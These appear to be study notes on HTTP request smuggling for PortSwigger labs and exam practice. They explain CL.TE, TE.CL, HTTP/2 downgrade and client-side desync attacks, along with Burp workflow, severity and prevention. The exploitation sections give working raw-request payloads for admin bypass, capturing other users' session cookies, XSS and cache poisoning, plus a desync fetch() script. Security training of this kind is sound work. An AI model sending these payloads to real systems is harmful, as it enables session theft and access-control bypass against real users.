**5. Turbo Intruder, via the extension** — `Extensions → HTTP Request Smuggler → Smuggle attack (TE.CL)` opens a Turbo Intruder script that recomputes the chunk size **at runtime on every send**. That is the only automatic path.

> **The extension does NOT count bytes for you in Repeater.** It has no chunk-size calculator and will not repair a hand-written payload. Use method 4 once methods 1–3 are muscle memory, not instead of them.

### Worked example — with and without a smuggled body

| Smuggled request | Bytes | Chunk size |
|---|---|---|
| `GPOST` + 2 headers + blank line, **no body** | 89 | `59` |
| `GPOST` + 2 headers + blank line + `x=1` | 92 | `5c` |

The no-body variant works, but renders as **two blank lines** before the `0` — the first ends the smuggled request's headers (inside the count), the second is the CRLF terminating the chunk (outside it):

```http
59
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-length: 43


0

```

> Prefer the `x=1` version. Not because 89 is wrong, but because a visible `x=1` makes the chunk boundary obvious, and a stack of identical blank lines is impossible to proofread.

> **Recalculate after every edit.** Changing `/` to `/admin`, adding a `Host:` line, pasting a longer cookie — each one changes the chunk size. "It worked a minute ago" is almost always a stale chunk size.

> The smuggled request carries its own `Content-Length: 15` on purpose — it makes the back-end wait for a body and swallow the victim's request line. That is the trick used later to *capture* requests.

**Lab:** [HTTP request smuggling, basic TE.CL vulnerability](https://portswigger.net/web-security/request-smuggling/lab-basic-te-cl) — Apprentice

## CL.TE vs TE.CL — the root difference

The name always reads **front-end first, back-end second**. `CL.TE` = front-end honours `Content-Length`, back-end honours `Transfer-Encoding`. `TE.CL` is the mirror image.

### The rule underneath both

> **Every desync works the same way: make the back-end finish reading the body EARLIER than the front-end finished forwarding it.** Whatever the front-end sent but the back-end did not consume is the leftover, and the leftover is the prefix.

So the only real question is: *what mechanism do I use to make the back-end stop early?* The answer follows directly from which header the back-end trusts.

| Back-end trusts | Make it stop early with | Variant |
|---|---|---|
| `Transfer-Encoding` | a terminating `0` chunk, placed early | **CL.TE** |
| `Content-Length` | a tiny `Content-Length`, e.g. `4` | **TE.CL** |

That single choice determines everything else — where the smuggled request sits, which number you calculate, and which number is a lie.

### CL.TE — the terminator comes FIRST

```http
POST / HTTP/1.1
Content-Length: 61              ← must be big enough to cover EVERYTHING below
Transfer-Encoding: chunked

0                               ┐ back-end (TE) sees the terminating chunk
                                ┘ and declares the body finished HERE
GET /admin HTTP/1.1             ← never consumed → becomes the prefix
Foo: x
```

```
front-end (CL=61): forwards all 61 bytes
back-end  (TE)   : body = "0\r\n\r\n" (5 bytes) → 56 bytes left over
```

### TE.CL — the terminator comes LAST

```http
POST / HTTP/1.1
Content-Length: 4               ← the lie: back-end reads only "5c\r\n"
Transfer-Encoding: chunked

5c                              ┐ back-end (CL) consumes these 4 bytes
GPOST / HTTP/1.1                ┘ and declares the body finished HERE
Content-Type: application/x-www-form-urlencoded
Content-Length: 15              ← everything from GPOST down is left over

x=1
0
```

```
front-end (TE)  : reads the 92-byte chunk + the 0-chunk → forwards all of it
back-end (CL=4) : body = "5c\r\n" → everything after is left over
```

### Side by side

| | **CL.TE** | **TE.CL** |
|---|---|---|
| Front-end honours | `Content-Length` | `Transfer-Encoding` |
| Back-end honours | `Transfer-Encoding` | `Content-Length` |
| Back-end stops at | the `0` chunk | byte N of `Content-Length` |
| Smuggled request sits | **after** `0\r\n\r\n` | **inside** the chunk, after the size line |
| Terminating `0` is | at the **start** of the body | at the **end** of the body |
| Which number lies | neither — `CL` must be honest and cover everything | `Content-Length: 4` is the lie |
| What you calculate | outer `Content-Length` = `5 + len(smuggled)` | chunk size = `len(smuggled)` in **hex** |
| Chunk size needed | none — no real chunk is ever sent | yes, and it must be exact |

> **The compressed version:** in CL.TE you hide the request *behind an end-of-body marker only the back-end recognises*. In TE.CL you hide it *behind a length limit only the back-end respects*.

> Note the asymmetry in effort: CL.TE needs no chunk-size arithmetic at all, because the only chunk you send is the `0` terminator. TE.CL is the one where a miscounted `5c` costs you an evening. That is why CL.TE is usually the easier first solve even though the labs present them as equals.

### Why both exist in the real world

```
CL.TE  → front-end does not support chunked at all (or strips it), back-end is RFC-correct
TE.CL  → front-end is RFC-correct (TE wins), back-end is a legacy app server that only does CL
```

> Neither is "the normal one". Which you get is decided purely by the pairing of software in front of and behind the connection — which is why you always probe **both** directions before concluding a target is not vulnerable.

## TE.TE — obfuscating the Transfer-Encoding header

Both servers *support* `TE`, so neither is naively CL-based. You need to make **exactly one of them** fail to see it. Then it collapses back into CL.TE or TE.CL.

```http
Transfer-Encoding: xchunked
Transfer-Encoding : chunked          ← space before the colon
Transfer-Encoding: chunked
Transfer-Encoding: x                 ← two TE headers, parsers pick different ones
Transfer-Encoding:[TAB]chunked
[SPACE]Transfer-Encoding: chunked    ← leading space makes it a continuation line
X: X[\n]Transfer-Encoding: chunked   ← smuggle the header via an embedded newline
Transfer-Encoding
 : chunked                           ← folded header
Transfer-Encoding: chunked, identity
Transfer-Encoding: CHUNKED           ← case
```

**Method:** for each obfuscation, run both the CL.TE probe and the TE.CL probe. One combination will produce a timeout — that tells you *which side* you fooled.

> To type a raw tab or a bare `\n` inside a header value, use Burp's hex editor tab in Repeater. The raw editor will not let you.

**Lab:** [HTTP request smuggling, obfuscating the TE header](https://portswigger.net/web-security/request-smuggling/lab-obfuscating-te-header) — Apprentice

---

## Exploitation

Detection is a party trick. These are the seven things you actually do with it.

### 1. Bypass front-end security controls

The classic. The front-end enforces `/admin`; the back-end trusts whatever the front-end forwards. Smuggle the request *past* the check.

The smuggled request is identical in both variants — **only the wrapper changes.** Write the inner request once, then wrap it according to which desync you confirmed.

**The inner request** (identical for CL.TE and TE.CL):

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
```

```
135 bytes  =  0x87
```

**CL.TE wrapper** — terminator first, outer `Content-Length` honest (`135 + 5`):

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 140
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
```

**TE.CL wrapper** — chunk size carries the length, outer `Content-Length` is the lie:

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

87
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0


```

> `Content-Length: 4` is exactly `8` `7` `\r` `\n`. If the chunk size grows to three hex digits (a smuggled request over 255 bytes), the outer `CL` becomes **5**, not 4. It counts the size line, not the request.

Send twice: the first poisons, the second collects the response.

**Why the inner `Content-Length: 15` with only `x=1`:** the back-end is told to expect 15 bytes but gets 3. It waits for the remaining 12, which are taken from the **next** request on the socket. That absorbs the follow-up's opening bytes instead of leaving a mangled hybrid request and a confusing error. Any small over-declaration works; the point is that it must over-declare.

> Front-ends often restrict `/admin` to `localhost`. The back-end decides "is this localhost?" from a header the front-end normally rewrites — so add `Host: localhost` to the smuggled request. You are past the filter now, so you get to state the Host yourself. If you get an error naming the real check, read it: it tells you exactly which header to forge.

> **Two-step lab pattern:** smuggle `GET /admin` first to read the real delete URL off the page, then smuggle `GET /admin/delete?username=carlos`. Do not guess the second URL — the chunk size changes with it, so a guessed path costs you a recount as well as a retry.

**Labs:** [bypass front-end security controls, CL.TE](https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-cl-te) · [bypass front-end security controls, TE.CL](https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-te-cl)

### 2. Reveal front-end request rewriting

Before you can forge the internal header, you must **learn its name and value**. Make the back-end echo the victim request into a reflected parameter.

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Length: 130
Transfer-Encoding: chunked

0

POST /search HTTP/1.1
Host: vulnerable.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 200

search=
```

```
The smuggled request declares Content-Length: 200 but supplies only "search=".
The back-end waits for 200 bytes → the NEXT request's headers fill the gap
→ they come back rendered inside the search results page.
```

**Result you are hunting for:**

```
X-vuln-Frontend-IP: 10.0.0.7
X-Forwarded-For: 203.0.113.9
```

> Tune the inner `Content-Length`: too small and you truncate before the interesting header, too large and the back-end times out waiting. Start at 200 and walk it up. **Use a reflected sink** — search, feedback, comment — anything that echoes input back.

**This lab is two smuggles, and they have different shapes.** Do not merge them.

```
step 1 — REVEAL : smuggle a request to a reflected sink with an oversized inner CL
                  → the victim's headers land in the parameter and come back rendered
                  → read the header name off the page

step 2 — FORGE  : smuggle GET /admin directly, carrying the header you just learned
                  → no search, no reflection, no sink. The sink was step 1 scaffolding.
```

> **The trap:** putting the step-2 request inside `search=`. Anything after `search=` is a **form value** — the app searches for the literal text `GET /admin HTTP/1.1...` and returns 0 results. Anything after `0\r\n\r\n` is a **request**. There is no nesting in smuggling; the smuggled request sits *beside* yours in the byte stream, never inside its body.

```
[ POST / ... CL:124 TE:chunked ]     ← your request, ends at the 0-chunk
0
                                     ← back-end stops reading HERE
[ GET /admin ... ]                   ← leftover → becomes a request in its own right
```

**Step 2 payload:**

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 124
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-abcdef-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

> Confirm with `/admin` before going for `/admin/delete?username=carlos`. A 200 on `/admin` proves the forge worked; only then does the path change matter — and it changes both the inner length and the outer `CL` (here `124 → 147`).

> No `Host` in the smuggled request is deliberate: the front-end never sees it, so nothing is added or rewritten, and the back-end serves its default vhost. A `400` means this back-end wants one — add it and recount.

**Lab:** [Exploit HTTP request smuggling to reveal front-end request rewriting](https://portswigger.net/web-security/request-smuggling/exploiting/lab-reveal-front-end-request-rewriting)

### 3. Capture another user's request (session theft)

Same mechanic, different sink: store it instead of reflecting it.

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Length: 256
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Host: vulnerable.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 400
Cookie: session=YOUR_OWN_SESSION

csrf=YOUR_CSRF&postId=5&name=a&email=a@a.net&website=&comment=
```

The victim's request — **including their `Cookie: session=...`** — lands inside your comment. Read it on the blog post, steal the cookie, become them.

**Pitfalls that make this fail:**

```
- comment= must be the LAST parameter, or the victim's data lands in a field the app drops
- The victim's request body may end with & → truncates your comment. Retry.
- Inner Content-Length too large → the comment never posts (still waiting). Lower it.
- The captured request may be an asset fetch (/image.png) with no cookie. Just re-send and wait.
```

**Lab:** [Exploit HTTP request smuggling to capture other users' requests](https://portswigger.net/web-security/request-smuggling/exploiting/lab-capture-other-users-requests)

### 4. Deliver reflected XSS with no user interaction

Normal reflected XSS needs the victim to click your link. Smuggled reflected XSS needs nothing — you inject it into *their* request.

Find a reflection in a header (classic: `User-Agent` echoed into the page), then:

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Length: 213
Transfer-Encoding: chunked

0

GET /post?postId=5 HTTP/1.1
User-Agent: "/><script>alert(document.cookie)</script>
Content-Length: 5

x=1
```

> This upgrades reflected XSS from "requires a phishing click" to "stored-XSS-grade, fires on the next visitor". Reflect that in your report's severity rating.

**Lab:** [Exploit HTTP request smuggling to deliver reflected XSS](https://portswigger.net/web-security/request-smuggling/exploiting/lab-deliver-reflected-xss)

### 5. On-site redirect → open redirect → cache poisoning

Many apps redirect `/home` → `https://<Host header>/home/`. The redirect target is built from the **`Host` header** — which you control in the smuggled request.

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Length: 61
Transfer-Encoding: chunked

0

GET /home HTTP/1.1
Host: evil.net
Foo: x
```

The victim's request gets `301 Location: https://evil.net/home/`. If the victim's request was for `/resources/js/tracking.js`, **the cache now stores your redirect against that JS URL** → every visitor loads your script → site-wide stored XSS.

```
Chain: smuggling → open redirect → web cache poisoning → mass XSS
```

**Labs:** [Exploit HTTP request smuggling to perform web cache poisoning](https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-poisoning)

### 6. Web cache deception

Inverse direction: instead of putting *your* content into the cache, put the **victim's private page** into a cache entry you can read.

```http
0

GET /private/account-details HTTP/1.1
X-Ignore: x
```

The victim's next request is for `/static/style.css`; the back-end answers it with *their* account page; the cache stores that response under the static URL. You then fetch `/static/style.css` and read their data.

> Difference in one line: **poisoning** = your payload served to victims. **Deception** = victim's data served to you.

**Lab:** [Exploit HTTP request smuggling to perform web cache deception](https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-deception)

### 7. Response queue poisoning

The heaviest variant. Instead of prefixing the victim's request, you smuggle a **complete** request. The back-end now answers *two* requests for every one the front-end sent, and the response queue slips by one forever.

```
front-end sent:  A  B  C
back-end sent:   A1 A2 B  C          ← one extra response
front-end maps:  A→A1,  B→A2,  C→B   ← every user gets the PREVIOUS user's response
```

You then just refresh in a loop and harvest other people's responses — session cookies included — until the connection is closed.

```
Requirements: the smuggled request must be COMPLETE (own request line, Host, and no
dangling Content-Length). Then the desync survives instead of resolving itself.
```

---

## HTTP/2 — why modern stacks are still vulnerable

> **Your question, answered directly:** HTTP/2 **end to end** is structurally immune — a message's length is an explicit property of the DATA frames, not a header you parse out of text, so there is nothing to disagree about. But almost nobody runs h2 end to end. The CDN speaks h2 to you and **downgrades to HTTP/1.1** to the origin. That rewrite is where the vulnerability lives — and HTTP/2 *adds* attack surface that HTTP/1.1 never had.

```
   you ──HTTP/2──▶ FRONT-END ──rewrites into HTTP/1.1──▶ BACK-END
                       ▲                                   ▲
              length is unambiguous here      length comes from the headers the
              (frame-based)                   front-end just wrote for you
```

### The downgrade rewrite

To build the HTTP/1.1 request, the front-end must **invent a length header**. It should use the real frame length. If instead it copies a `content-length` header you supplied, you control the back-end's idea of the length while the front-end uses the true one.

| Name | What you send in h2 | Back-end sees | Effect |
|---|---|---|---|
| **H2.CL** | a `content-length` header that lies | downgraded request with your bogus `CL` | the tail becomes a prefix |
| **H2.TE** | a `transfer-encoding: chunked` header | back-end honours chunked, front-end used frame length | prefix / response queue poisoning |
| **H2.0** | any body at all | back-end ignores the body | whole body is a prefix |

```
:method  POST
:path    /
:authority  vulnerable.net
content-length  0           ← a lie; your body is longer

GET /admin HTTP/1.1
Host: vulnerable.net
```

> HTTP/2 forbids `Transfer-Encoding` outright. A front-end that forwards it anyway is already broken — which is exactly why H2.TE works where H2.CL was patched.

### CRLF injection — the HTTP/2-exclusive vector

HTTP/1.1 headers are text, so a proxy can reject a `\r\n` in a value. HTTP/2 headers are **binary length-prefixed strings** — `\r\n` is just data, perfectly legal. On downgrade it becomes a real header separator.

```
foo: bar\r\nTransfer-Encoding: chunked        ← injects a header the front-end never validated
foo: bar\r\n\r\nGET /admin HTTP/1.1\r\nHost: x ← injects an ENTIRE second request (request splitting)
```

Also injectable in HTTP/2 **pseudo-headers**, which have no HTTP/1.1 equivalent to sanity-check:

```
:path      /x HTTP/1.1\r\nHost: evil\r\n\r\nGET /admin     ← inject a full request line
:method    GET /admin HTTP/1.1\r\nHost:                     ← method smuggling
:authority ambiguous host value
```

> In Burp Repeater use the **Inspector → Request attributes / header table** to type these. The raw view cannot represent an h2 header containing a newline; the Inspector table can.

**Labs:** [H2.CL request smuggling](https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-cl-request-smuggling) · [HTTP/2 request smuggling via CRLF injection](https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-request-smuggling-via-crlf-injection) · [HTTP/2 request splitting via CRLF injection](https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-request-splitting-via-crlf-injection)

### Hidden HTTP/2 support

A front-end may not advertise h2 in ALPN but still speak it. Force it:

```
Settings → Network → HTTP → Allow HTTP/2 ALPN override
Repeater → Request attributes → Protocol: HTTP/2
```

> Sites that "only support HTTP/1.1" according to the browser have been found fully h2-capable — and vulnerable — behind the scenes.

### Request tunnelling

When back-end connections are **not** shared between users, you cannot poison a victim. You can still smuggle a request down *your own* connection and read the answer — this bypasses front-end access controls and leaks internal headers, and it survives the "we disabled connection reuse" mitigation.

```
Non-blind trick: make the front-end send HEAD, so it does not read the body length
correctly, and the tunnelled response gets appended to yours.
```

---

## CL.0 — the single-server variant

Some endpoints **ignore the request body completely** — static files, redirects, server errors, some `/robots.txt` handlers. If the back-end ignores the body but the front-end forwarded it, the entire body becomes a prefix. No `Transfer-Encoding` needed, no malformed request at all — **a fully browser-compatible request**.

```http
POST /resources/images/logo.png HTTP/1.1
Host: vulnerable.net
Content-Length: 40

GET /admin HTTP/1.1
Foo: x
```

**Testing method:**

```
1. Pick candidate endpoints that plausibly ignore bodies (static, redirects, 404 handlers)
2. Send the pair on one connection, twice
3. Watch for the second response answering the SMUGGLED path
4. Repeat per endpoint — CL.0 is endpoint-specific, not site-wide
```

**Lab:** [CL.0 request smuggling](https://portswigger.net/web-security/request-smuggling/browser/cl-0/lab-cl-0-request-smuggling)

## Client-side desync

Because the CL.0 payload is a *normal* request, a **browser** can send it. You make the victim's own browser poison its own connection to the target, then make it follow up with a request whose response you can read.

```js
fetch('https://vulnerable.net/resources/images/logo.png', {
    method: 'POST',
    body: 'GET /admin HTTP/1.1\r\nFoo: x',
    mode: 'no-cors',
    credentials: 'include'
}).catch(() => {
    location = 'https://vulnerable.net/capture'   // second request rides the poisoned socket
})
```

> This is the reason smuggling matters even for a site with a single server and no proxy. It also lets you attack hosts you cannot reach yourself — the victim's browser is inside the network, you are not.

**Labs:** [Client-side desync](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync/lab-client-side-desync) · [Server-side pause-based request smuggling](https://portswigger.net/web-security/request-smuggling/browser/pause-based-desync/lab-server-side-pause-based-request-smuggling)

## Pause-based desync

Some servers only ignore the body **after a timeout**. Send the headers, pause a few seconds mid-request, then send the body — the server has already given up on the body and treats it as a new request. Turbo Intruder can pause mid-request; Repeater cannot.

---

## Burp Extension — HTTP Request Smuggler

Written by James Kettle (the researcher behind the whole technique). **Burp Suite Professional only** — it drives Burp's scanner API.

### What it actually does — and does not

```
DOES:     automate DETECTION across many variants and obfuscations, with retries
          and statistical timing analysis you cannot do by hand
DOES NOT: exploit anything. It finds the desync; the payload is still your job
```

> Treat it as a very good *detector*. Every lab in this section is solvable in Repeater by hand, and you should solve the three Apprentice ones by hand before you let the extension touch them — otherwise you learn the button, not the bug.

### Install

```
Extensions → BApp Store → "HTTP Request Smuggler" → Install
(also install: Turbo Intruder — the extension hands off to it)
```

### Using it

```
Right-click any request  →  Extensions  →  HTTP Request Smuggler  →
   ├── Smuggle probe            ← START HERE. Timing + differential desync detection
   ├── Smuggle attack (CL.TE)   ← opens Turbo Intruder pre-loaded with a CL.TE attack
   └── Smuggle attack (TE.CL)   ← same, TE.CL
```

**`Smuggle probe`** is the one you use 95% of the time. It fires a matrix of probes — CL.TE, TE.CL, every `Transfer-Encoding` obfuscation from the list above, plus CL.0 / H2 variants depending on your settings — and reports hits as **Burp scanner issues**, not as an extension pane.

```
Where results appear:  Dashboard → Issue activity      (Target → Issues too)
Look for:              "HTTP Request Smuggling"  /  "Desync"  /  "CL.0"
Read:                  the issue's Request/Response tabs — it shows the exact
                       probe that worked. Copy THAT into Repeater and build from it.
```

**The extension's own tab** (top-level `HTTP Request Smuggler`) holds the tuning knobs. The ones that matter:

```
- POC / attack style        → how aggressively it tries to prove the finding
- enable HTTP/2 techniques  → turn ON for modern targets (H2.CL / H2.TE / CRLF)
- try chunk-truncate, etc.  → extra obfuscation families; slower, finds more
- risky / aggressive modes  → may break the target's connections for real users
```

> Read the tab before your first run against anything you do not own. Defaults are chosen for *finding bugs*, not for *not disrupting production*.

**`Smuggle attack (CL.TE / TE.CL)`** does not attack on its own — it opens a **Turbo Intruder** window with a Python script already wired for the desync it found: correct chunk sizes, correct `Content-Length`, connection reuse, and a loop. You edit the smuggled request inside the script and run it. This is how you do the attacks Repeater is too slow for — response queue poisoning, or winning the race against real traffic.

### When not to trust it

```
- No finding ≠ not vulnerable. Timing detection is noisy; slow networks eat the signal.
  Always hand-probe the CL.TE / TE.CL timing pair yourself before moving on.
- A finding ≠ exploitable. It may desync only your own connection (still useful — tunnelling).
- On labs: if you ran it and the lab now behaves oddly, RESET the lab. A stuck poisoned
  connection looks exactly like "my payload is wrong" and will waste your evening.
```

### Exam workflow — fast, time-safe (don't burn minutes)

**One-time setup (before the exam, once):**
```
Repeater ⚙  → Update Content-Length: OFF      ← or every manual smuggle self-corrupts
Repeater     → Default to HTTP/2: OFF          ← smuggling needs raw HTTP/1.1
Settings     → Connections → "Set Connection: keep-alive"; enable connection reuse
Extensions   → HTTP Request Smuggler + Turbo Intruder installed & loaded
HRS tab      → enable HTTP/2 techniques: ON     ← modern exam stacks (H2.CL/H2.TE/CRLF)
HRS tab      → attack style: default/"POC" (NOT maximally aggressive — it breaks lab sockets)
```

**Per-app triage (≈5 min cap — smuggling is only ~1 of 3 apps, if any):**
```
1. Pick a POST endpoint with a body (login, search, comment) — NOT a static GET.
2. Right-click → HTTP Request Smuggler → Smuggle probe.      ← fire and keep testing other vulns
3. Also hand-probe the timing pair yourself in Repeater (don't trust silence):
     CL.TE: CL just past headers + bad chunk → BACKEND hangs ~ delay
     TE.CL: TE chunked + oversized CL        → FRONTEND hangs ~ delay
4. Check Dashboard → Issue activity for "Request Smuggling / Desync / CL.0".
5. No probe hit AND no timing delay after ~5 min → it's not this app's bug. MOVE ON.
```

**When the probe hits:**
```
6. Open the issue → copy the EXACT winning probe request into Repeater.
7. Fix the two numbers by hand (byte-count the chunk; set outer CL to reach only the chunk line).
8. Can't do it in Repeater (queue poisoning / racing real traffic)?
     → Smuggle attack (CL.TE / TE.CL) → edit smuggled req in the Turbo Intruder script → run.
9. Send the attack request TWICE (poison, then retrieve) — or let the "victim" request ride it.
```

**Time-savers that prevent the classic dead-ends:**
```
- Lab acting weird after a run (nothing solves, random 302s)? A poisoned socket looks
  identical to "my payload is wrong." RESET THE LAB first, re-send, THEN debug the payload.
- Burp "helpfully" rewrote your Content-Length → you forgot to turn Update CL off.
- Chunk size off by a few bytes = total failure. Count with a script, not by eye (0x = hex).
- Request upgraded to HTTP/2 silently → your TE/CL headers mean nothing. Force HTTP/1.1.
- Don't run aggressive modes on the exam: a broken front-end socket can wedge the whole app.
```

> **Exam rule of thumb:** probe early as part of recon on each app, hand-verify the timing pair, and **hard-cap it at ~5 minutes** per app. Smuggling is high-effort; if the signal isn't there, it isn't the intended path — spend the time on SQLi/XSS/access-control which appear far more often.

### Related extensions

```
Turbo Intruder     — required for the handoff; also for pause-based desync
Param Miner        — same author; finds the hidden headers you forge after "front-end rewriting"
Logger++           — confirm which protocol (h1/h2) each request actually used
```

---

## Diagnostics — why your lab is not solving

| Symptom | Cause |
|---|---|
| Payload has no effect at all, response always normal | Burp sent **HTTP/2**. Disable "Default to HTTP/2" and re-check in Logger |
| CL.TE payload silently does nothing, no error | Outer `Content-Length` still holds the **probe** value (`4`/`6`). The front-end forwards only that many bytes; the smuggled request never leaves it |
| `Content-Length` keeps changing by itself | **"Update Content-Length" is still ticked** in the Repeater menu |
| Second request behaves normally | Requests went down **different connections** — use a Repeater tab group → "Send group in sequence (single connection)" |
| `Unrecognized method` never appears | You sent the pair only once. The first request poisons, the **second** collects |
| `500` on an otherwise correct-looking payload | Right arithmetic, **wrong wrapper** — TE.CL shape on a CL.TE target (or the reverse). Re-read which server supports chunked |
| TE.CL returns 400 Bad Request | Chunk size is decimal, or you forgot it is **hex**, or the trailing `\r\n\r\n` after `0` is missing |
| Worked once, now nothing | The back-end socket rotated, or your prefix was consumed by a real user. Re-send |
| Smuggled request times out forever | Its inner `Content-Length` is larger than what ever arrives. Lower it |
| Captured request has no cookie | You caught an asset request. Wait and repeat — the victim bot loops |
| Everything broke after running the extension | Poisoned connection stuck. **Reset the lab**, then re-test by hand |

> **The habit that fixes most of these:** after every failed attempt, open Logger++ / Logger and look at the **bytes actually sent**. Not what you typed — what went on the wire. Smuggling is a byte-level bug and only byte-level evidence settles the argument.

## Severity — what is actually reportable

> **Supporting HTTP/1.1 is not a vulnerability.** Not Low, not Informational. It is the baseline protocol of the web, and reporting it as a finding costs credibility on everything else in the report.

The logic does not run backwards:

```
h2 end-to-end        → no length ambiguity possible  → immune by construction
HTTP/1.1 in the path → ambiguity is POSSIBLE         → vulnerable only IF two parsers
                                                        actually disagree
```

A correctly configured HTTP/1.1 chain — both ends parsing `CL`/`TE` identically, rejecting ambiguous requests, closing the connection on a parse error — is secure. The bug is never the protocol version; the bug is **the disagreement between two specific parsers**.

| Observation | Finding? | Typical severity |
|---|---|---|
| Server speaks HTTP/1.1 | No | — |
| Front-end downgrades h2 → h1 | No, on its own | — |
| Back-end reuses connections across users | No, on its own | — |
| Desync **demonstrated**, self-connection only (tunnelling) | Yes | Medium–High — front-end access control bypass |
| Desync **demonstrated**, poisons other users' requests | Yes | High |
| Another user's session cookie captured / response queue poisoning | Yes | Critical |

```
precondition you noticed   →  "the front-end downgrades to HTTP/1.1"
evidence                   →  "Unrecognized method GPOST"
impact                     →  someone else's session= cookie inside my comment
```

> Severity comes from **demonstrated cross-user impact**, never from the architecture you observed. "Use HTTP/2 end to end" belongs in the *Remediation* paragraph of a finding you already proved — not in the findings list as an issue of its own.

> Practical consequence for lab and exam work: "the target speaks HTTP/1.1" is not a promising signal, it only says the attack class applies. The first real signal is **a timing hang on one probe but not the other**.

## Prevention

```
1. HTTP/2 end to end, downgrading disabled          ← the only structural fix
2. If downgrading is unavoidable: validate the rewritten HTTP/1.1 request —
   reject newlines in header values, colons in header names, spaces in the method
3. Front-end normalizes ambiguous requests; back-end REJECTS anything still ambiguous
   and CLOSES the TCP connection
4. Never assume a request has no body (this is the root cause of CL.0 and client-side desync)
5. Close the connection on any server-level parsing exception
6. Disabling back-end connection reuse mitigates victim-facing attacks but NOT request tunnelling
```

## HTTP Request Smuggling — Quick Decision Tree

```
Is there a front-end (CDN / proxy / LB)?   → headers: Via, X-Cache, CF-Ray, Server
  ├── NO  → still test CL.0 + client-side desync (single server is enough)
  └── YES → continue

Which protocol do I speak to the front-end?
  ├── HTTP/1.1 only
  │     ├── CL.TE timing probe   (TE + CL:4, no terminator)   → hang = CL.TE
  │     ├── TE.CL timing probe   (TE + CL:6, 0-chunk then X)  → hang = TE.CL
  │     └── neither hangs → TE.TE: walk the obfuscation list, re-run both probes
  └── HTTP/2 supported (check with ALPN override — it may be hidden)
        ├── does the front-end downgrade?   (send an invalid CL and watch)
        ├── H2.CL  → lie in content-length
        ├── H2.TE  → send transfer-encoding: chunked (illegal in h2 = strong signal)
        └── CRLF in a header value / pseudo-header → smuggling or full request splitting

Desync confirmed — which impact can I prove?
  ├── connections shared between users?
  │     ├── YES → prefix attacks: bypass controls / capture requests / XSS / cache poisoning
  │     │         complete smuggled request → RESPONSE QUEUE POISONING (highest impact)
  │     └── NO  → request TUNNELLING: bypass front-end controls, leak internal headers
  └── cache in front?  → poisoning (your payload to them) or deception (their data to you)

Need an internal header value before you can forge it?
  └── smuggle a request to a REFLECTED sink with an oversized inner Content-Length
      → the victim's headers come back rendered in the page
```

> **Order that saves time:** timing probe → differential confirmation → *then* pick an impact. Do not start writing a cache-poisoning chain until you have seen one `Unrecognized method GPOST`.

---

## Lab Progress Tracker — HTTP Request Smuggling

**Do them in this order.** Each row builds on the one above; skipping the Apprentice three is why the rest feels like a dark forest.

### Stage 1 — Mechanics (do these by hand, no extension)
- [x] [Basic CL.TE vulnerability](https://portswigger.net/web-security/request-smuggling/lab-basic-cl-te) — *Apprentice* — solved 2026-09-17
- [x] [Basic TE.CL vulnerability](https://portswigger.net/web-security/request-smuggling/lab-basic-te-cl) — *Apprentice* — solved 2026-09-17
- [ ] [Obfuscating the TE header](https://portswigger.net/web-security/request-smuggling/lab-obfuscating-te-header) — *Apprentice*

### Stage 2 — Impact
- [ ] [Bypass front-end security controls, CL.TE](https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-cl-te)
- [ ] [Bypass front-end security controls, TE.CL](https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-te-cl)
- [ ] [Reveal front-end request rewriting](https://portswigger.net/web-security/request-smuggling/exploiting/lab-reveal-front-end-request-rewriting)
- [ ] [Capture other users' requests](https://portswigger.net/web-security/request-smuggling/exploiting/lab-capture-other-users-requests)
- [ ] [Deliver reflected XSS](https://portswigger.net/web-security/request-smuggling/exploiting/lab-deliver-reflected-xss)
- [ ] Turn an on-site redirect into an open redirect
- [ ] [Web cache poisoning](https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-poisoning)
- [ ] [Web cache deception](https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-deception)

### Stage 3 — HTTP/2 and advanced
- [ ] [H2.CL request smuggling](https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-cl-request-smuggling)
- [ ] [HTTP/2 request smuggling via CRLF injection](https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-request-smuggling-via-crlf-injection)
- [ ] [HTTP/2 request splitting via CRLF injection](https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-request-splitting-via-crlf-injection)
- [ ] Response queue poisoning via H2.TE request smuggling
- [ ] Bypass front-end controls via HTTP/2 request tunnelling
- [ ] Web cache poisoning via HTTP/2 request tunnelling

### Stage 4 — Browser-powered
- [ ] [CL.0 request smuggling](https://portswigger.net/web-security/request-smuggling/browser/cl-0/lab-cl-0-request-smuggling)
